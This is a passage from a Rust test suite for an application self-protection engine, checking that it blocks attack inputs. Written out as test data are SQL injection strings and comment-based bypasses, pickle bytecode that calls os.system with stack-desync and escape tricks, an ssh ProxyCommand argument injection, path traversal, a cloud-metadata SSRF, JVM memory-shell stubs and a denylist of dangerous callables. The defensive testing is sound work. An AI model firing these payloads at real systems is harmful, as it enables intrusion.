    assert_ne!(parsed.flags & VERDICT_FLAG_EMIT_EVENT, 0);
    assert_eq!(parsed.detail_code, 1234);
    assert_eq!(parsed.class_uid, OCSF_CLASS_RASP_DETECTION);
    assert_eq!(parsed.rule_id_str().len(), 28);
    assert_eq!(parsed.ioa_id_str().len(), 20);

    // 6. Malformed frames rejected safely
    assert!(decode_frame(b"NOPE").is_err());
    assert!(VerdictWire::from_bytes(&[0u8; 32]).is_err());
}

#[test]
fn policy_json_parsing_clamps_fuel_budget() {
    let raw = r#"{
        "version": 7,
        "mode": "enforcing",
        "fuel_budget": 10,
        "sinks": { "sql": true, "command": false }
    }"#;
    let parsed = AppSecPolicy::from_json_str(raw).unwrap();
    assert_eq!(parsed.version, 7);
    assert_eq!(parsed.mode, AppProtectionMode::Enforcing);
    assert_eq!(parsed.mode.as_str(), "enforcing");
    assert_eq!(parsed.fuel_budget, MIN_FUEL_BUDGET);
    assert!(parsed.sinks.sql);
    assert!(!parsed.sinks.command);
    assert!(parsed.sinks.ssrf);
}

#[test]
fn adversarial_edge_cases_and_runtime_overrides() {
    // 1. Go ORDER BY column allowlist
    let mut policy = AppSecPolicy::default_compatible();
    policy
        .runtime_overrides
        .golang
        .allowed_order_by_columns
        .push("created_at".to_string());
    policy
        .runtime_overrides
        .python
        .allowed_pickle_modules
        .push("posix.system".to_string());
    policy
        .runtime_overrides
        .jvm
        .allow_dynamic_class_prefixes
        .push("com.corp.generated.".to_string());
    policy
        .runtime_overrides
        .jvm
        .allowed_deser_prefixes
        .push("com.corp.dto.".to_string());
    policy
        .runtime_overrides
        .jvm
        .blocked_deser_prefixes
        .push("com.corp.dto.LegacyUnsafe".to_string());
    policy
        .runtime_overrides
        .nodejs
        .allowed_proto_keys
        .push("customSafeFlag".to_string());
    policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.sink.custom".to_string(),
        ioa_id: "IOA-APP-VP-SINK".to_string(),
        enabled: true,
        route_prefix: None,
        method: None,
        targets: vec![PatchTarget::SinkTarget],
        literals: vec!["FORBIDDEN_TABLE".to_string()],
        dfa_pattern: None,
        block_in_compatible: true,
        http_status: 451,
    });
    let engine = Engine::new(policy).unwrap();

    // Disallowed ORDER BY column triggers order_by_injection when allowlist is configured
    let req_disallowed = req_with_params(&["secret_hash DESC"]);
    let res_disallowed = engine.evaluate_sink(
        Some(&req_disallowed),
        &SinkPayload::Sql {
            dialect: SqlDialect::Postgres,
            query: "SELECT id FROM users ORDER BY secret_hash DESC".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res_disallowed.action, VerdictAction::BlockRequest);
    assert_eq!(res_disallowed.rule_id, "sql.order_by_injection");

    // Allowed ORDER BY column passes
    let req_allowed = req_with_params(&["created_at ASC"]);
    let res_allowed = engine.evaluate_sink(
        Some(&req_allowed),
        &SinkPayload::Sql {
            dialect: SqlDialect::Postgres,
            query: "SELECT id FROM users ORDER BY created_at ASC".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(res_allowed.action, VerdictAction::Allow);

    // Sink-targeted virtual patch triggers with custom HTTP 451
    let sink_vp = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: "SELECT * FROM FORBIDDEN_TABLE WHERE id = 1".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(sink_vp.action, VerdictAction::BlockRequest);
    assert_eq!(sink_vp.rule_id, "vp.sink.custom");
    assert_eq!(sink_vp.http_status, 451);

    // Allowlisted Pickle callable passes
    let v4_posix = build_pickle_v4_stack_global("posix", "system", "id");
    assert_eq!(
        engine
            .evaluate_sink(None, &SinkPayload::PythonPickle { data: v4_posix })
            .action,
        VerdictAction::Allow
    );

    // Allowlisted JVM dynamic class prefix passes
    let gen_class = build_test_jvm_class(
        "com/corp/generated/FilterProxy",
        "java/lang/Object",
        &["javax/servlet/Filter"],
        &["java/lang/ProcessBuilder"],
    );
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::JvmClassLoad {
                    class_name: "com.corp.generated.FilterProxy".to_string(),
                    has_code_source: false,
                    bytecode: gen_class,
                },
            )
            .action,
        VerdictAction::Allow
    );

    // Explicit blocked_deser_prefixes overrides allowed_deser_prefixes
    let blocked_dto = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: "com.corp.dto.LegacyUnsafeHolder".to_string(),
            hierarchy: Vec::new(),
            jndi_uri: String::new(),
        },
    );
    assert_eq!(blocked_dto.action, VerdictAction::BlockRequest);
    assert_eq!(blocked_dto.rule_id, "deser.blocked_class");

    // Node.js allowed_proto_keys suppresses matching proto pollution report
    let allowed_proto = VmDetectionReport {
        runtime: "nodejs".to_string(),
        detector_id: "nodejs.proto_pollution.gadget".to_string(),
        category: "prototype_pollution".to_string(),
        high_confidence: true,
        summary: "proto key set".to_string(),
        evidence: "Object.prototype.customSafeFlag".to_string(),
        stack_frames: Vec::new(),
        dump_id: String::new(),
    };
    assert_eq!(
        engine.adjudicate_vm_report(None, &allowed_proto).action,
        VerdictAction::Allow
    );
}

#[test]
fn binary_parsers_handle_memo_translet_and_corrupt_inputs_safely() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // Pickle v4 memoized BINGET -> STACK_GLOBAL (`posix.system`)
    let mut memo_pickle = Vec::new();
    memo_pickle.extend_from_slice(&[0x80, 0x04]); // PROTO 4
    memo_pickle.extend_from_slice(&[0x8c, 5]);
    memo_pickle.extend_from_slice(b"posix");
    memo_pickle.extend_from_slice(&[b'q', 0]); // BINPUT 0
    memo_pickle.push(b'0'); // POP
    memo_pickle.extend_from_slice(&[b'h', 0]); // BINGET 0 ("posix")
    memo_pickle.extend_from_slice(&[0x8c, 6]);
    memo_pickle.extend_from_slice(b"system");
    memo_pickle.push(0x93); // STACK_GLOBAL
    memo_pickle.push(b'.'); // STOP
    let res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: memo_pickle });
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "python.pickle.rce_opcode");

    // JVM AbstractTranslet codeless subclass (without needing Filter interface)
    let translet = build_test_jvm_class(
        "com/corp/TemplatesPayload",
        "com/sun/org/apache/xalan/internal/xsltc/runtime/AbstractTranslet",
        &[],
        &[],
    );
    let translet_res = engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.TemplatesPayload".to_string(),
            has_code_source: false,
            bytecode: translet,
        },
    );
    assert_eq!(translet_res.action, VerdictAction::BlockRequest);
    assert_eq!(translet_res.rule_id, "jvm.memshell.bytecode");

    // Truncated / malformed 0xCAFEBABE and malformed Pickle never panic
    let corrupt_class = vec![0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 65, 0, 50, 1, 0xFF, 0xFF];
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::JvmClassLoad {
                    class_name: "Broken".to_string(),
                    has_code_source: false,
                    bytecode: corrupt_class,
                },
            )
            .action,
        VerdictAction::Allow
    );

    let corrupt_pickle = vec![
        0x80, 0x04, 0x8d, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x7F,
    ];
    let corrupt_res = engine.evaluate_sink(
        None,
        &SinkPayload::PythonPickle {
            data: corrupt_pickle,
        },
    );
    assert_eq!(corrupt_res.action, VerdictAction::FailOpenBudget);

    // Multi-byte UTF-8 truncation safety in VerdictWire
    let utf8_eval = EvalResult {
        action: VerdictAction::CircuitIsolated,
        http_status: 503,
        rule_id: "规则标识_测试多字节截断边界安全验证_abcdef".to_string(),
        ioa_id: "告警编号_多字节边界测试".to_string(),
        category: "workload_isolation".to_string(),
        enforcement_action: "circuit_isolated",
        detail: String::new(),
        evidence: String::new(),
        fuel_consumed: 7,
        class_uid: OCSF_CLASS_ENTRY_PATCH,
        dump_id: None,
    };
    let wire = VerdictWire::from_eval_result(&utf8_eval);
    let raw = wire.to_bytes();
    let rt = VerdictWire::from_bytes(&raw).unwrap();
    assert!(rt.rule_id_str().len() <= 28);
    assert!(rt.ioa_id_str().len() <= 20);
    assert_eq!(rt.http_status, 503);
    assert_eq!(rt.action, VerdictAction::CircuitIsolated);
}

#[test]
fn wire_tlv_round_trip_all_remaining_sink_variants() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // CommandExec
    let cmd_sink = SinkPayload::CommandExec {
        program: "/usr/bin/ssh".to_string(),
        args: vec!["-oProxyCommand=sh -c id".to_string(), "host".to_string()],
        via_shell: false,
    };
    let req = req_with_params(&["-oProxyCommand=sh -c id"]);
    let frame = encode_eval_frame(Some(&req), &cmd_sink);
    assert_eq!(
        decode_frame(&frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: Some(req),
            sink: cmd_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&frame).unwrap().action,
        VerdictAction::BlockRequest
    );

    // FileAccess with archive_root
    let file_sink = SinkPayload::FileAccess {
        path: "../escape.sh".to_string(),
        write: true,
        archive_root: Some("/tmp/unpack".to_string()),
    };
    let frame = encode_eval_frame(None, &file_sink);
    assert_eq!(
        decode_frame(&frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: None,
            sink: file_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&frame).unwrap().action,
        VerdictAction::BlockRequest
    );

    // SsrfConnect with port and resolved_ips
    let ssrf_sink = SinkPayload::SsrfConnect {
        host_or_url: "http://100.100.100.200/latest/meta-data/".to_string(),
        resolved_ips: vec!["100.100.100.200".to_string()],
        port: 80,
    };
    let frame = encode_eval_frame(None, &ssrf_sink);
    assert_eq!(
        decode_frame(&frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: None,
            sink: ssrf_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&frame).unwrap().action,
        VerdictAction::BlockRequest
    );

    // JvmClassLoad with raw_bytes
    let jvm_sink = SinkPayload::JvmClassLoad {
        class_name: "com.corp.OrderCacheHelper".to_string(),
        has_code_source: false,
        bytecode: build_test_jvm_class(
            "com/corp/OrderCacheHelper",
            "java/lang/Object",
            &["javax/servlet/Filter"],
            &["java/lang/Runtime", "getRuntime"],
        ),
    };
    let frame = encode_eval_frame(None, &jvm_sink);
    assert_eq!(
        decode_frame(&frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: None,
            sink: jvm_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&frame).unwrap().action,
        VerdictAction::BlockRequest
    );

    // PythonPickle with raw_bytes
    let pickle_sink = SinkPayload::PythonPickle {
        data: build_pickle_v4_stack_global("subprocess", "Popen", "whoami"),
    };
    let frame = encode_eval_frame(None, &pickle_sink);
    assert_eq!(
        decode_frame(&frame).unwrap(),
        DecodedFrame::EvalLexicalSink {
            request: None,
            sink: pickle_sink,
            flags: 0,
        }
    );
    assert_eq!(
        engine.evaluate_wire(&frame).unwrap().action,
        VerdictAction::BlockRequest
    );
}

#[test]
fn c03_wire_tlv_lossy_utf8_never_aborts_or_bypasses_rasp() {
    use xdr_appsec_engine::{
        FrameKind, SinkKind, TAG_DIALECT, TAG_HEADER_KV, TAG_PARAM_VALUE, TAG_SINK_FLAGS,
        TAG_SINK_KIND, TAG_TARGET_PRIMARY,
    };

    // Hand-craft a valid TLV frame whose header and param contain invalid UTF-8 `[0xff, 0xfe]`,
    // paired with a live SQLi sink so a single bad byte can never abort decoding to bypass RASP.
    let mut frame = Vec::new();
    frame.extend_from_slice(WIRE_MAGIC);
    frame.push(WIRE_VERSION);
    frame.push(FrameKind::EvalLexicalSink.as_u8());
    frame.extend_from_slice(&0u16.to_be_bytes()); // flags
    frame.extend_from_slice(&6u16.to_be_bytes()); // tlv_count

    let push_tlv = |buf: &mut Vec<u8>, tag: u8, val: &[u8]| {
        buf.push(tag);
        buf.extend_from_slice(&(val.len() as u32).to_be_bytes());
        buf.extend_from_slice(val);
    };

    push_tlv(&mut frame, TAG_HEADER_KV, b"X-Raw: \xff\xfe");
    push_tlv(&mut frame, TAG_PARAM_VALUE, b"bad\xff\xfevalue");
    push_tlv(&mut frame, TAG_SINK_KIND, &[SinkKind::Sql.as_u8()]);
    push_tlv(&mut frame, TAG_DIALECT, &[SqlDialect::MySql.as_u8()]);
    push_tlv(&mut frame, TAG_SINK_FLAGS, &[0]);
    push_tlv(
        &mut frame,
        TAG_TARGET_PRIMARY,
        b"SELECT * FROM users WHERE id = 1 OR 1=1",
    );

    let decoded = decode_frame(&frame).expect("invalid UTF-8 bytes must decode lossily");
    match decoded {
        DecodedFrame::EvalLexicalSink {
            request: Some(req), ..
        } => {
            assert_eq!(req.headers.len(), 1);
            assert!(req.headers[0].1.contains('\u{FFFD}'));
            assert_eq!(req.param_values.len(), 1);
            assert!(req.param_values[0].contains('\u{FFFD}'));
        }
        other => panic!("unexpected decoded frame: {other:?}"),
    }

    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();
    let res = engine
        .evaluate_wire(&frame)
        .expect("evaluate_wire must not error on lossy UTF-8");
    assert_eq!(res.action, VerdictAction::BlockRequest);
}

#[test]
fn c04_sql_mysql_conditional_comments_and_single_comment_taint() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    for dialect in [SqlDialect::MySql, SqlDialect::Ansi] {
        // Untainted conditional-comment UNION SELECT & tautology MUST block.
        let union_q = "SELECT * FROM users WHERE id = 1 /*!50000 UNION SELECT 1,2*/";
        let res_union_untainted = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect,
                query: union_q.to_string(),
                parameterized: false,
            },
        );
        assert_eq!(
            res_union_untainted.action,
            VerdictAction::BlockRequest,
            "untainted conditional UNION SELECT must block in {dialect:?}"
        );

        let taut_q = "SELECT * FROM users WHERE id = 1 /*!50000 OR 1=1*/";
        let res_taut_untainted = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect,
                query: taut_q.to_string(),
                parameterized: false,
            },
        );
        assert_eq!(
            res_taut_untainted.action,
            VerdictAction::BlockRequest,
            "untainted conditional OR 1=1 must block in {dialect:?}"
        );

        // No-space after version digits (`/*!50000UNION SELECT 1,2*/`) and 0-digit `/*!...*/`.
        let compact_q = "SELECT * FROM users WHERE id = 1 /*!50000UNION SELECT 1,2*/";
        assert_eq!(
            engine
                .evaluate_sink(
                    None,
                    &SinkPayload::Sql {
                        dialect,
                        query: compact_q.to_string(),
                        parameterized: false,
                    },
                )
                .action,
            VerdictAction::BlockRequest
        );

        // Tainted conditional-comment payloads MUST block via token_escape.
        let req_union = req_with_params(&["/*!50000 UNION SELECT 1,2*/"]);
        let res_union_tainted = engine.evaluate_sink(
            Some(&req_union),
            &SinkPayload::Sql {
                dialect,
                query: union_q.to_string(),
                parameterized: false,
            },
        );
        assert_eq!(res_union_tainted.action, VerdictAction::BlockRequest);
        assert_eq!(res_union_tainted.rule_id, "sql.token_escape");

        let req_taut = req_with_params(&["/*!50000 OR 1=1*/"]);
        let res_taut_tainted = engine.evaluate_sink(
            Some(&req_taut),
            &SinkPayload::Sql {
                dialect,
                query: taut_q.to_string(),
                parameterized: false,
            },
        );
        assert_eq!(res_taut_tainted.action, VerdictAction::BlockRequest);
        assert_eq!(res_taut_tainted.rule_id, "sql.token_escape");
    }

    // Single-token SQL Comment taint (`covered_indices.len() == 1`) MUST block.
    let comment_req = req_with_params(&["--bypass"]);
    let comment_res = engine.evaluate_sink(
        Some(&comment_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: "SELECT * FROM users WHERE id = 1 --bypass".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(comment_res.action, VerdictAction::BlockRequest);
    assert_eq!(comment_res.rule_id, "sql.token_escape");
}

#[test]
fn h03_l02_sql_parameterized_structural_ci_taint_dialects_and_sql_policy() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. Parameterized=true with structural exploit IN the SQL template MUST block,
    // while genuine bound parameter values stay 100% zero-FP allowed.
    let hybrid_exploits = [
        (
            SqlDialect::Postgres,
            "SELECT * FROM users WHERE tenant_id = $1; DROP TABLE users",
        ),
        (
            SqlDialect::Postgres,
            "SELECT * FROM users WHERE tenant_id = $1; SELECT password FROM secrets",
        ),
        (
            SqlDialect::MySql,
            "SELECT * FROM users WHERE id = ? INTO OUTFILE '/tmp/pwn.php'",
        ),
        (
            SqlDialect::MySql,
            "SELECT * FROM users WHERE id = ? AND SLEEP(5)",
        ),
        (
            SqlDialect::Postgres,
            "SELECT * FROM users WHERE id = $1 AND PG_SLEEP(5)",
        ),
        (
            SqlDialect::Mssql,
            "SELECT * FROM users WHERE id = @id; WAITFOR DELAY '0:0:5'",
        ),
        (SqlDialect::Ansi, "SELECT * FROM users WHERE id = ? OR 1=1"),
    ];
    for (dialect, q) in hybrid_exploits {
        let res = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect,
                query: q.to_string(),
                parameterized: true,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::BlockRequest,
            "parameterized template exploit `{q}` must block"
        );
    }

    // Legitimate bound parameter containing `' OR 1=1 --` stays zero-FP allowed.
    let req_bound = req_with_params(&["' OR 1=1 --", "1; DROP TABLE users"]);
    assert_eq!(
        engine
            .evaluate_sink(
                Some(&req_bound),
                &SinkPayload::Sql {
                    dialect: SqlDialect::Postgres,
                    query: "SELECT * FROM users WHERE bio = $1".to_string(),
                    parameterized: true,
                },
            )
            .action,
        VerdictAction::Allow
    );

    // 2. Case-insensitive taint matching (>= 4 chars) and StringLit boundary crossing.
    let ci_req = req_with_params(&["alice' like 'a"]);
    let ci_res = engine.evaluate_sink(
        Some(&ci_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: "SELECT * FROM users WHERE name = 'ALICE' LIKE 'A'".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(ci_res.action, VerdictAction::BlockRequest);
    assert_eq!(ci_res.rule_id, "sql.token_escape");

    // Crossing StringLit boundary into any second token (even non-keyword) blocks.
    let str_escape_req = req_with_params(&["bob' extra"]);
    let str_escape_res = engine.evaluate_sink(
        Some(&str_escape_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Ansi,
            query: "SELECT * FROM users WHERE name = 'bob' extra'".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(str_escape_res.action, VerdictAction::BlockRequest);
    assert_eq!(str_escape_res.rule_id, "sql.token_escape");

    // 3. Postgres 60-byte dollar tag (NAMEDATALEN <= 64).
    let long_tag = "a".repeat(60);
    let pg_param = format!("x${long_tag}$ OR 1=1 --");
    let pg_query = format!("SELECT * FROM notes WHERE body = ${long_tag}${pg_param}${long_tag}$");
    let pg_req = req_with_params(&[&pg_param]);
    assert_eq!(
        engine
            .evaluate_sink(
                Some(&pg_req),
                &SinkPayload::Sql {
                    dialect: SqlDialect::Postgres,
                    query: pg_query,
                    parameterized: false,
                },
            )
            .action,
        VerdictAction::BlockRequest
    );

    // 4. MSSQL doubled `]]` escape inside `[...]`.
    let mssql_safe = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::Mssql,
            query: "SELECT [col]]name] FROM [dbo].[users] WHERE id = @id".to_string(),
            parameterized: true,
        },
    );
    assert_eq!(mssql_safe.action, VerdictAction::Allow);

    let mssql_escape_req = req_with_params(&["x] OR 1=1 --"]);
    let mssql_escape = engine.evaluate_sink(
        Some(&mssql_escape_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::Mssql,
            query: "SELECT [x] OR 1=1 --] FROM [dbo].[users]".to_string(),
            parameterized: false,
        },
    );
    assert_eq!(mssql_escape.action, VerdictAction::BlockRequest);

    // 5. UNION [ALL|DISTINCT] [(] SELECT, generalized tautologies, and expanded stacked queries.
    let structural_queries = [
        "SELECT id FROM users WHERE id = 1 UNION DISTINCT SELECT 2",
        "SELECT id FROM users WHERE id = 1 UNION (SELECT 2)",
        "SELECT id FROM users WHERE id = 1 UNION ALL (SELECT 2)",
        "SELECT id FROM users WHERE id = 1 OR 1<2",
        "SELECT id FROM users WHERE id = 1 OR 1!=2",
        "SELECT id FROM users WHERE id = 1 OR TRUE",
        "SELECT id FROM users WHERE id = 1 OR (1)=(1)",
        "SELECT id FROM users WHERE id = 1 OR 1 LIKE 1",
        "SELECT id FROM users WHERE id = 1; SELECT secret FROM vault",
        "SELECT id FROM users WHERE id = 1; CALL pwn()",
        "SELECT id FROM users WHERE id = 1; CREATE TABLE pwn(x int)",
        "SELECT id FROM users WHERE id = 1; DO $$ BEGIN END $$",
        "SELECT id FROM users WHERE id = 1; SET role admin",
        "SELECT id FROM users WHERE id = 1; DECLARE @x int",
    ];
    for q in structural_queries {
        let res = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect: SqlDialect::Postgres,
                query: q.to_string(),
                parameterized: false,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::BlockRequest,
            "structural SQLi `{q}` must block"
        );
    }

    // 6. Top-level `sql_policy.allowed_order_by_columns` + 64-token ORDER BY lookback.
    let mut sql_pol = AppSecPolicy::default_compatible();
    sql_pol
        .sql_policy
        .allowed_order_by_columns
        .push("created_at".to_string());
    let sql_engine = Engine::new(sql_pol).unwrap();

    // Build an ORDER BY clause with 20 preceding columns (> old 16-token cap, < new 64-token cap).
    let prefix_cols = (1..=20)
        .map(|i| format!("c{i}"))
        .collect::<Vec<_>>()
        .join(", ");
    let bad_col_req = req_with_params(&["secret_col DESC"]);
    let deep_order_res = sql_engine.evaluate_sink(
        Some(&bad_col_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query: format!("SELECT id FROM items ORDER BY {prefix_cols}, secret_col DESC"),
            parameterized: false,
        },
    );
    assert_eq!(deep_order_res.action, VerdictAction::BlockRequest);
    assert_eq!(deep_order_res.rule_id, "sql.order_by_injection");

    let good_col_req = req_with_params(&["created_at DESC"]);
    let deep_order_ok = sql_engine.evaluate_sink(
        Some(&good_col_req),
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query: format!("SELECT id FROM items ORDER BY {prefix_cols}, created_at DESC"),
            parameterized: false,
        },
    );
    assert_eq!(deep_order_ok.action, VerdictAction::Allow);
}

#[test]
fn c05_pickle_typed_vm_stack_escapes_ext_dotted_attr_and_denylist() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. POP-desynced STACK_GLOBAL: push "posix", "system", "decoy", POP, STACK_GLOBAL.
    let mut pop_desync = vec![0x80, 0x04];
    pop_desync.extend_from_slice(&[0x8c, 5]);
    pop_desync.extend_from_slice(b"posix");
    pop_desync.extend_from_slice(&[0x8c, 6]);
    pop_desync.extend_from_slice(b"system");
    pop_desync.extend_from_slice(&[0x8c, 5]);
    pop_desync.extend_from_slice(b"decoy");
    pop_desync.push(b'0'); // POP discards "decoy"
    pop_desync.push(0x93); // STACK_GLOBAL resolves ("posix", "system")!
    pop_desync.push(b'.');
    let res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: pop_desync });
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.rule_id, "python.pickle.rce_opcode");

    // 2. POP_MARK-desynced STACK_GLOBAL.
    let mut pop_mark_desync = vec![0x80, 0x04];
    pop_mark_desync.extend_from_slice(&[0x8c, 2]);
    pop_mark_desync.extend_from_slice(b"os");
    pop_mark_desync.push(b'('); // MARK
    pop_mark_desync.extend_from_slice(&[0x8c, 4]);
    pop_mark_desync.extend_from_slice(b"junk");
    pop_mark_desync.push(b'1'); // POP_MARK removes MARK + "junk"
    pop_mark_desync.extend_from_slice(&[0x8c, 6]);
    pop_mark_desync.extend_from_slice(b"system");
    pop_mark_desync.push(0x93); // STACK_GLOBAL("os", "system")
    pop_mark_desync.push(b'.');
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::PythonPickle {
                    data: pop_mark_desync
                }
            )
            .action,
        VerdictAction::BlockRequest
    );

    // 3. Escaped STRING (`S` with `\x..` and octal escapes) feeding STACK_GLOBAL.
    let mut escaped_s = vec![0x80, 0x04];
    escaped_s.extend_from_slice(br#"S'\x70\x6f\x73\x69\x78'"#);
    escaped_s.push(b'\n');
    escaped_s.extend_from_slice(br#"S'\163\171\163\164\145\155'"#);
    escaped_s.push(b'\n');
    escaped_s.push(0x93); // STACK_GLOBAL("posix", "system")
    escaped_s.push(b'.');
    let res_s = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: escaped_s });
    assert_eq!(res_s.action, VerdictAction::BlockRequest);
    assert_eq!(res_s.rule_id, "python.pickle.rce_opcode");

    // 4. Escaped UNICODE (`V` with `\u....` escapes) feeding STACK_GLOBAL.
    let mut escaped_v = vec![0x80, 0x04];
    escaped_v.extend_from_slice(br"V\u006f\u0073");
    escaped_v.push(b'\n');
    escaped_v.extend_from_slice(br"V\u0073\u0079\u0073\u0074\u0065\u006d");
    escaped_v.push(b'\n');
    escaped_v.push(0x93); // STACK_GLOBAL("os", "system")
    escaped_v.push(b'.');
    let res_v = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: escaped_v });
    assert_eq!(res_v.action, VerdictAction::BlockRequest);
    assert_eq!(res_v.rule_id, "python.pickle.rce_opcode");

    // 5. EXT1 MUST block in `compatible` mode (`high_confidence: true`).
    let ext1_payload = vec![0x80, 0x04, 0x82, 0x01, b'.'];
    let ext1_res = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: ext1_payload });
    assert_eq!(ext1_res.action, VerdictAction::BlockRequest);
    assert_eq!(ext1_res.rule_id, "python.pickle.ext_registry");

    // 6. Dotted `attr` traversal in STACK_GLOBAL MUST block.
    let dotted_payload = build_pickle_v4_stack_global("collections", "sys.modules", "x");
    let dotted_res = engine.evaluate_sink(
        None,
        &SinkPayload::PythonPickle {
            data: dotted_payload,
        },
    );
    assert_eq!(dotted_res.action, VerdictAction::BlockRequest);
    assert_eq!(dotted_res.rule_id, "python.pickle.rce_opcode");

    // 7. Expanded dangerous module/callable denylist.
    let dangerous_targets = [
        ("_posixsubprocess", "fork_exec"),
        ("pkgutil", "resolve_name"),
        ("pydoc", "locate"),
        ("types", "FunctionType"),
        ("io", "open"),
        ("pathlib", "Path"),
        ("codecs", "open"),
        ("cProfile", "run"),
        ("profile", "run"),
        ("trace", "Trace"),
        ("logging.config", "listen"),
        ("builtins", "type"),
        ("builtins", "vars"),
        ("builtins", "globals"),
        ("builtins", "locals"),
        ("os", "environ"),
        ("os", "open"),
        ("os", "write"),
        ("os", "symlink"),
        ("os", "rename"),
    ];
    for (module, attr) in dangerous_targets {
        let payload = build_pickle_v4_stack_global(module, attr, "x");
        let r = engine.evaluate_sink(None, &SinkPayload::PythonPickle { data: payload });
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "pickle target `{module}.{attr}` must block"
        );
    }
}

#[test]
fn c08_m04_l01_jvm_cp_alloc_bomb_hijack_types_codeless_exec_and_prefix_boundary() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. C-08: 16-byte forged `cp_count = 0xFFFF` must NOT allocate 2 MiB or panic;
    // rejected immediately before CP allocation with tiny fuel consumption.
    let alloc_bomb = vec![
        0xCA, 0xFE, 0xBA, 0xBE, // magic
        0x00, 0x00, // minor
        0x00, 0x41, // major (65)
        0xFF, 0xFF, // forged constant_pool_count = 65535
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ];
    let bomb_res = engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.evil.AllocBomb".to_string(),
            has_code_source: false,
            bytecode: alloc_bomb,
        },
    );
    assert_eq!(bomb_res.action, VerdictAction::Allow);
    assert!(
        bomb_res.fuel_consumed < 100,
        "forged cp_count should abort early without consuming/allocating 65535 entries, consumed={}",
        bomb_res.fuel_consumed
    );

    // 2. M-04 + REV-C03: Expanded WEB_HIJACK_TYPES without exec sinks audit at startup
    // (`req == None`) in compatible mode and block mid-request (`req.is_some()`).
    let expanded_web_types = [
        "org/springframework/web/filter/OncePerRequestFilter",
        "org/springframework/web/filter/GenericFilterBean",
        "org/springframework/web/servlet/mvc/AbstractController",
        "io/netty/channel/ChannelInboundHandlerAdapter",
        "org/eclipse/jetty/server/handler/AbstractHandler",
        "com/sun/net/httpserver/HttpHandler",
        "io/undertow/server/HttpHandler",
    ];
    let active_req = req_with_params(&[]);
    for web_type in expanded_web_types {
        let bc = build_test_jvm_class("com/evil/Shell", web_type, &[], &["handle"]);
        let r_startup = engine.evaluate_sink(
            None,
            &SinkPayload::JvmClassLoad {
                class_name: "com.evil.Shell".to_string(),
                has_code_source: false,
                bytecode: bc.clone(),
            },
        );
        assert_eq!(
            r_startup.action,
            VerdictAction::AuditWouldBlock,
            "startup codeless class extending `{web_type}` without exec sink must audit in compatible mode"
        );
        let r_mid_req = engine.evaluate_sink(
            Some(&active_req),
            &SinkPayload::JvmClassLoad {
                class_name: "com.evil.Shell".to_string(),
                has_code_source: false,
                bytecode: bc,
            },
        );
        assert_eq!(
            r_mid_req.action,
            VerdictAction::BlockRequest,
            "mid-request codeless class extending `{web_type}` must block in compatible mode"
        );
    }

    // 3. M-04: Codeless class referencing exec/defineClass sinks WITHOUT direct WEB_HIJACK_TYPES.
    for sink_sym in ["java/lang/ProcessBuilder", "defineClass"] {
        let bc = build_test_jvm_class("com/evil/Stager", "java/lang/Object", &[], &[sink_sym]);
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::JvmClassLoad {
                class_name: "com.evil.Stager".to_string(),
                has_code_source: false,
                bytecode: bc,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "codeless class referencing `{sink_sym}` must block"
        );
